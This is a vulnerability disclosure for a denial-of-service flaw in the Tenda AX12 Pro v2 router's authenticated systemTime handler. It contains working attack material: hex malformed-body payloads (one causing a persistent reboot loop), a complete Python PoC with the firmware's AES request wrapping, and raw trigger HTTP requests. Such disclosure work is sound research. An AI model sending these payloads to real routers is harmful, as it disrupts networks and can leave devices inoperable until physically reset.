# Tenda AX12 Pro v2 - Denial of Service via Improper Input Validation in setModules (systemTime)

### Information

Vendor: Tenda

Affected Product: AX12 Pro v2 (AX3000 dual-band Wi-Fi 6 router)

Affected Firmware Version: V16.03.49.44_cn (hardware version V2.0)

Vendor Homepage: https://www.tenda.com.cn/

Vendor Contact Information: Product Security Incident Response Team (PSIRT): productsecure@tenda.cn (PGP supported; official Product Security Advisory page: https://old.tendacn.com/page/securityadvisory)

![Vendor contact information](images/00_vendor_contact.png)

Affected Component: Authenticated HTTP management service (TCP/80), POST /;stok=<token>/goform/setModules?modules=systemTime

### Description

Tenda AX12 Pro v2 router firmware V16.03.49.44_cn (hardware version V2.0) contains an improper input validation vulnerability in the authenticated HTTP management interface for the systemTime configuration module. Insufficient validation of malformed request body input or oversized values supplied to the systemTime.timeZone parameter in setModules requests disrupts the HTTP management service and in severe cases can result in persistent denial of service requiring manual recovery. An authenticated attacker with access to the web management interface can exploit this issue to cause a denial of service, and repeated requests may result in sustained service unavailability.

### Exploit Demo

**Prerequisites**
- Target: Tenda AX12 Pro v2, hardware version V2.0, firmware V16.03.49.44_cn, with the authenticated HTTP management service reachable on TCP/80.
- Valid administrator credentials for the web management interface.
- Direct network access to the web management interface for the PoC and the MSG requests.
- A power-cycle method to restore a known-good state after each trigger (and physical access to the WPS/RESET button where the trigger causes persistent failure).

**Device identification**

![Tenda AX12 Pro v2 device label](images/01_device_label.jpg)

The device label identifies the Tenda AX12 Pro v2 (AX3000 dual-band Wi-Fi 6 router, hardware version V2.0). Serial numbers, MAC addresses, and configuration secrets are pixelated.

![Tenda AX12 Pro v2 firmware and hardware version](images/02_firmware_version.png)

The router web interface reports software version V16.03.49.44_cn and hardware version V2.0.

**Confirmed trigger surface**

| # | Trigger form | Confirmed payload | Confirmed impact |
|---|---|---|---|
| 1 | Malformed raw JSON body in `POST /;stok=<token>/goform/setModules?modules=systemTime` | Recorded bodies of 407, 528, 6109, and 9245 bytes produce temporary unavailability; representative 407-byte body (654-byte UTF-8 logical body) reproduced 3/3. A 1562-byte body (2012-byte UTF-8 logical body) produced a persistent reboot loop in a single controlled run and required a physical WPS/RESET reset. | Connection closed without HTTP response; temporary outage for the smaller bodies; persistent reboot loop for the 1562-byte body. |
| 2 | Oversized `systemTime.timeZone` value | 1024 literal `A` characters (canonical, reproduced 3/3); 106-character non-ASCII string; `2147483647` followed by 2048 `A` characters; 8192 `%` characters; 32768 `A` characters | Connection closed without HTTP response; HTTP management unavailable for several seconds; power cycle restored service. |

The issue was identified by authenticated HTTP fuzzing of `setModules` and confirmed by controlled single-parameter replay and manual reproduction. Malformed bodies were sent as raw JSON bytes without reserialization; the firmware request wrapper converts the Latin-1-decoded string to UTF-8, producing 654 bytes from the 407-byte recorded body and 2012 bytes from the 1562-byte recorded body. The 1562-byte persistent variant was observed once and was not repeated because each run requires a physical WPS/RESET reset. Variant 2 changes only `systemTime.timeZone`; `systemTime.endSummerTime`, `systemTime.startSummerTime`, `systemTime.time`, and `systemTime.timeType` did not reproduce.

**Screenshot evidence map:** Variant 1 (malformed `systemTime` body) → [03_poc_terminal_case1.png](images/03_poc_terminal_case1.png), [04_device_state_browser_case1.png](images/04_device_state_browser_case1.png) for the 407-byte temporary body; no screenshot was captured for the 1562-byte persistent body. Variant 2 (oversized `systemTime.timeZone`) → [05_poc_terminal_case2.png](images/05_poc_terminal_case2.png), [06_device_state_browser_case2.png](images/06_device_state_browser_case2.png).

**Reproduction procedure**
1. Authenticate to the router management interface with `POST /login/Auth` and retain the returned `stok`, `sign`, and session cookie.
2. For the representative PoC, send `setModules?modules=systemTime` with `systemTime.timeZone` set to 1024 literal `A` characters (see MSG and PoC).
3. Observe that the connection closes without an HTTP response and that subsequent management requests fail or are temporarily unavailable.
4. For Variant 1, send the malformed logical body built from the 407-byte hex payload below. The 1562-byte hex payload is the persistent reboot-loop variant; test it only when physical WPS/RESET recovery is available.
5. For temporary variants, power-cycle the router; for the 1562-byte persistent variant, hold the WPS/RESET button to restore factory defaults.

**Variant 1 malformed bodies (hex)**
407 recorded bytes (654 UTF-8 bytes):
```text
7b2273797374656d54696d65223a7b2274696d6554797065223a2273796e63222c2274696d655a6f6e65223a22e081b8fc80808081b4e080bdc1acc1aafe8080808080aff88080819ef8808081b3e08186c18bfc80808080adf08081b607f8808081bbfe808080808185f8808080b7fe808080808189fc80808081affc80808081acc1bbe08186f0808180fe80808080819dc1acc191f08081affe8080808080bffe80808080819ff08080adfc80808080b6c1a0f08080a8f08081a252c1bdfc80808081b4fe8080808080a9f080818df0808185fe8080808080b268e081adfc80808081aa46f8808081a2fc80808080b6f88080818d407dfe8080808081b6fc80808080a44dfc80808080a6e08188f08080b3fc808080818f3e2efe8080808081927bfc80808081a7f8808080b9222c22737461727453756d6d657254696d65223a22323032362d332d322d372030323a3030222c22656e6453756d6d657254696d65223a22323032362d31312d312d372030323a3030222c2274696d65223a22323032362d31322d32312031313a31353a3437227d7d
```
1562 recorded bytes (2012 UTF-8 bytes; persistent reboot loop):
```text
7b2273797374656d54696d65223a7b2274696d6554797065223a223635353138222c2274696d655a6f6e65223a22f08081ade081adfc8080808195fc808080819968fe8080808080b5f0808199c0b3f080819f5be081b4e080bff080818afe8080808081aef8808081b8f08080a2e080a1e080b73af080819ffc80808080a1f8808080b6fc80808080abf8808081a305c18cfe8080808080abfc8080808195f88080819af08081b2e08188f080819f495cc0b54ffe8080808081a705fe80808080818101c188e08184f88080818ae08196c182c18bfc8080808180c1a4fe8080808080a3f8808080ac29c18cf08081affc8080808193c0a002fc8080808198e08188e081affe8080808081bbf8808081bac1b2f8808081bb2ae081b7fe8080808081adfe808080808193f880808198fc8080808182f8808080b9fc80808081a7e080b3fc80808080abfe8080808080bdfe8080808080aee08195fe80808080819ef8808081adc186f88080818efc80808081a540f08081b9fe8080808080bf53fe8080808080b0f880808199f0808199f8808080a669fc80808081b8e081bcf8808080bd76f080819df8808080aae080acf8808081ab6af08081adf8808081bcfe8080808080a3fc80808081a7fe8080808081b1f8808081842ff080819cfc80808080af7af8808081adfe808080808198f880808194c19704c1a4fc80808080b1e0819d222c22737461727453756d6d657254696d65223a22323032362d332d322d372030323a3030222c22656e6453756d6d657254696d65223a22323032362d31312d312d372030323a3030323032362d31312d312d372030323a3030323032362d31312d312d372030323a3030323032362d31312d312d372030323a3030323032362d31312d312d372030323a3030323032362d31312d312d372030323a3030323032362d31312d312d372030323a3030323032362d31312d312d372030323a3030323032362d31312d312d372030323a3030323032362d31312d312d372030323a3030323032362d31312d312d372030323a3030323032362d31312d312d372030323a3030323032362d31312d312d372030323a3030323032362d31312d312d372030323a3030323032362d31312d312d372030323a3030323032362d31312d312d372030323a3030323032362d31312d312d372030323a3030323032362d31312d312d372030323a3030323032362d31312d312d372030323a3030323032362d31312d312d372030323a3030323032362d31312d312d372030323a3030323032362d31312d312d372030323a3030323032362d31312d312d372030323a3030323032362d31312d312d372030323a3030323032362d31312d312d372030323a3030323032362d31312d312d372030323a3030323032362d31312d312d372030323a3030323032362d31312d312d372030323a3030323032362d31312d312d372030323a3030323032362d31312d312d372030323a3030323032362d31312d312d372030323a3030323032362d31312d312d372030323a3030323032362d31312d312d372030323a3030323032362d31312d312d372030323a3030222c2274696d65223a22323032362d31322d32312031313a31353a3437323032362d31322d32312031313a31353a3437323032362d31322d32312031313a31353a3437323032362d31322d32312031313a31353a3437323032362d31322d32312031313a31353a3437323032362d31322d32312031313a31353a3437323032362d31322d32312031313a31353a3437323032362d31322d32312031313a31353a3437323032362d31322d32312031313a31353a3437323032362d31322d32312031313a31353a3437323032362d31322d32312031313a31353a3437323032362d31322d32312031313a31353a3437323032362d31322d32312031313a31353a3437323032362d31322d32312031313a31353a3437323032362d31322d32312031313a31353a3437323032362d31322d32312031313a31353a3437323032362d31322d32312031313a31353a3437323032362d31322d32312031313a31353a3437323032362d31322d32312031313a31353a3437323032362d31322d32312031313a31353a3437323032362d31322d32312031313a31353a3437227d7d
```

**Verification and controls**
- Variant 1 temporary bodies: 407, 528, 6109, and 9245-byte recorded bodies matched the temporary outage; the 407-byte canonical body reproduced in 3/3 controlled runs. The separate 1562-byte body was observed once: HTTP connection closed, device became unavailable, the power cycle did not restore service, automated recovery attempts over approximately 11 minutes failed, and physical WPS/RESET restored operation.
- Variant 2: all five retained values matched the outage; the 1024-character canonical value reproduced in 3/3 controlled runs.
- Attribution: Variant 2 changed only `systemTime.timeZone`; other fields remained at baseline. Malformed bodies were transmitted as recorded without modifying other fields.
- Negative checks: `systemTime.endSummerTime`, `systemTime.startSummerTime`, `systemTime.time`, and `systemTime.timeType` did not reproduce. Baseline requests returned normal HTTP responses and health checks; a power cycle restored service after temporary runs.

**Manual reproduction evidence**

The captures and output excerpts below are from the actual human-run reproduction documented for this report; no screenshot or log content is synthesized. Local shell paths, private addresses, and session tokens are redacted.

**Variant 1 — Malformed raw JSON body (407-byte temporary body)**

Observed terminal output (excerpt from the manual reproduction record):
```text
[1/4] Checking pre-trigger health...
[Health] before trigger: HTTP 302 (reachable)
[2/4] Logged in; received session token and AES signing key
[3/4] >>> TRIGGER: POST /;stok=<STOK>/goform/setModules?modules=systemTime with a malformed raw JSON body (407 bytes) (654 UTF-8 bytes) <<<
[3/4] Trigger request ended with ConnectionError after 0.03 s
[Health] +1 s after trigger: ConnectionError (unavailable)
[Health] +5 s after trigger: HTTP 302 (reachable)
[Health] +10 s after trigger: HTTP 302 (reachable)
[Health] +15 s after trigger: HTTP 302 (reachable)
```

![Manual reproduction terminal output for malformed systemTime body](images/03_poc_terminal_case1.png)

*Manual PoC terminal output for Variant 1: the 407-byte malformed body (654 UTF-8 bytes) ends with `ConnectionError` after 0.03 seconds; the +1 second health check is unavailable and the management interface returns HTTP 302 at +5 seconds.*

![Browser error after the malformed systemTime body](images/04_device_state_browser_case1.png)

*Browser capture during the outage after Variant 1 shows `ERR_CONNECTION_REFUSED`; the private target address is redacted.*

The 1562-byte persistent reboot-loop variant was reproduced once in controlled replay and required physical WPS/RESET; no screenshot was captured for that variant and none is fabricated.

**Variant 2 — Oversized `systemTime.timeZone`**

Observed terminal output (excerpt from the manual reproduction record):
```text
[1/4] Checking pre-trigger health...
[Health] before trigger: HTTP 302 (reachable)
[2/4] Logged in; received session token and AES signing key
[3/4] >>> TRIGGER: POST /;stok=<STOK>/goform/setModules?modules=systemTime with an oversized systemTime.timeZone value (1024 characters) (1174 UTF-8 bytes) <<<
[3/4] Trigger request ended with ConnectionError after 0.02 s
[Health] +1 s after trigger: ConnectionError (unavailable)
[Health] +5 s after trigger: HTTP 302 (reachable)
[Health] +10 s after trigger: HTTP 302 (reachable)
[Health] +15 s after trigger: HTTP 302 (reachable)
```

![Manual reproduction terminal output for oversized systemTime.timeZone](images/05_poc_terminal_case2.png)

*Manual PoC terminal output for Variant 2: the 1024-character `systemTime.timeZone` request ends with `ConnectionError` after 0.02 seconds; the +1 second health check is unavailable and the management interface returns HTTP 302 at +5 seconds.*

![Browser error after the oversized systemTime.timeZone value](images/06_device_state_browser_case2.png)

*Browser capture during the outage after Variant 2 shows `ERR_CONNECTION_REFUSED`; the private target address is redacted.*

### POC

The following standalone Python 3 PoC reproduces the representative trigger. It requires `requests` and `pycryptodome`. Replace the placeholder target and credentials at the top of the script before execution.

```python
#!/usr/bin/env python3
"""Tenda AX12 Pro v2 systemTime.timeZone denial-of-service PoC.

Authorized testing only. Replace the placeholder target and credential values before execution.
"""
import base64
import hashlib
import json
import time
import urllib.parse

import requests
from Crypto.Cipher import AES
from Crypto.Util.Padding import pad

TARGET_IP = "192.0.2.10"  # replace with the authorized router IP
TARGET_PORT = 80
USERNAME = "<USERNAME>"  # replace with the web-management username
PASSWORD = "<PASSWORD>"  # replace with the web-management password
REQUEST_INTERVAL = 1.0
AES_IV = b"EU5H62G9ICGRNI43"
TRIGGER_VALUE = "A" * 1024
TRIGGER_BODY = json.dumps({"systemTime": {"timeType": "sync", "timeZone": TRIGGER_VALUE, "startSummerTime": "2026-3-2-7 02:00", "endSummerTime": "2026-11-1-7 02:00", "time": "2026-12-21 11:15:47"}}, ensure_ascii=False, separators=(",", ":"))


def login():
    session = requests.Session()
    payload = json.dumps({
        "userName": USERNAME,
        "password": hashlib.md5(PASSWORD.encode("utf-8")).hexdigest().upper(),
    }, separators=(",", ":"))
    response = session.post(
        f"http://{TARGET_IP}:{TARGET_PORT}/login/Auth",
        data=payload,
        headers={"Content-Type": "application/json; charset=UTF-8"},
        timeout=5,
    )
    data = response.json()
    if data.get("errCode") not in (0, "0"):
        raise RuntimeError(f"login rejected: errCode={data.get('errCode')}")
    return session, urllib.parse.unquote(str(data["stok"])), str(data["sign"])


def wrap_body(sign, plaintext):
    cipher = AES.new(sign.encode("utf-8"), AES.MODE_CBC, AES_IV)
    encrypted = cipher.encrypt(pad(plaintext.encode("utf-8"), AES.block_size))
    return json.dumps({"data": base64.b64encode(encrypted).decode("ascii")}, separators=(",", ":"))


def health(label):
    try:
        response = requests.get(f"http://{TARGET_IP}:{TARGET_PORT}/", timeout=2, allow_redirects=False)
        reachable = response.status_code in (200, 301, 302, 401, 403)
        print(f"[Health] {label}: HTTP {response.status_code} ({'reachable' if reachable else 'unavailable'})")
        return reachable
    except requests.RequestException as exc:
        print(f"[Health] {label}: {type(exc).__name__} (unavailable)")
        return False


def main():
    print("[1/4] Checking pre-trigger health...")
    health("before trigger")
    session, stok, sign = login()
    print("[2/4] Logged in; received session token and AES signing key")
    time.sleep(REQUEST_INTERVAL)

    plaintext = TRIGGER_BODY
    wire_body = wrap_body(sign, plaintext)
    url = f"http://{TARGET_IP}:{TARGET_PORT}/;stok={stok}/goform/setModules?modules=systemTime"
    headers = {
        "Connection": "keep-alive",
        "User-Agent": "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/159.0.0.0 Safari/537.36",
        "Accept": "application/json, text/plain, */*",
        "Content-Type": "application/json; charset=UTF-8",
        "Referer": f"http://{TARGET_IP}/index.html",
    }
    print(f"[3/4] >>> TRIGGER: POST /;stok=<STOK>/goform/setModules?modules=systemTime with oversized systemTime.timeZone ({len(TRIGGER_VALUE)} characters; body {len(TRIGGER_BODY.encode('utf-8'))} UTF-8 bytes) <<<")
    started = time.time()
    try:
        response = session.post(url, data=wire_body, headers=headers, timeout=(3.05, 25))
        print(f"[3/4] Response: HTTP {response.status_code}, {len(response.content)} bytes after {time.time() - started:.2f} s")
    except requests.RequestException as exc:
        print(f"[3/4] Trigger request ended with {type(exc).__name__} after {time.time() - started:.2f} s")

    health_start = time.time()
    for delay in (1, 5, 10, 15):
        wait = delay - (time.time() - health_start)
        if wait > 0:
            time.sleep(wait)
        health(f"at +{delay} s after trigger")


if __name__ == "__main__":
    main()
    print("[INFO] If the device is unavailable, power-cycle it before continuing.")
```

### MSG

The placeholder sequences `<STOK>`, `<SIGN>`, `<COOKIE>`, `<USERNAME>`, `<PASSWORD>`, `<TARGET_IP>` replace dynamic or private values. For authenticated POST requests the firmware expects the logical JSON body to be AES-128-CBC/PKCS7 encrypted with the per-session `sign` key and sent as `{"data":"<base64>"}`; the PoC implements this wrapping. Angle-bracket placeholders are not sent literally.

Precondition - authenticate and obtain the session token, sign key, and session cookie (not the trigger):
```http
POST /login/Auth HTTP/1.1
Host: <TARGET_IP>
Content-Type: application/json; charset=UTF-8
Content-Length: <LOGIN_BODY_LENGTH>

{"userName":"<USERNAME>","password":"<UPPERCASE_MD5(PASSWORD)>"}
```

The response is HTTP 200 JSON containing `stok=<STOK>`, `sign=<SIGN>`, and `Set-Cookie: <COOKIE>`.

>>> TRIGGER REQUEST <<<
```http
POST /;stok=<STOK>/goform/setModules?modules=systemTime HTTP/1.1
Host: <TARGET_IP>
Connection: keep-alive
Content-Length: 1591
User-Agent: Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/159.0.0.0 Safari/537.36
Accept: application/json, text/plain, */*
Content-Type: application/json; charset=UTF-8
Referer: http://<TARGET_IP>/index.html
Cookie: <COOKIE>

{"data":"<BASE64(AES-128-CBC-PKCS7(LOGICAL_BODY, key=<SIGN>, IV=EU5H62G9ICGRNI43))>"}
```

The logical body contains 1024 literal `A` characters in `systemTime.timeZone` (1174 UTF-8 bytes):
```json
{"systemTime":{"timeType":"sync","timeZone":"<1024 literal A characters>","startSummerTime":"2026-3-2-7 02:00","endSummerTime":"2026-11-1-7 02:00","time":"2026-12-21 11:15:47"}}
```

### Credit

```text
CRFuzzer
```
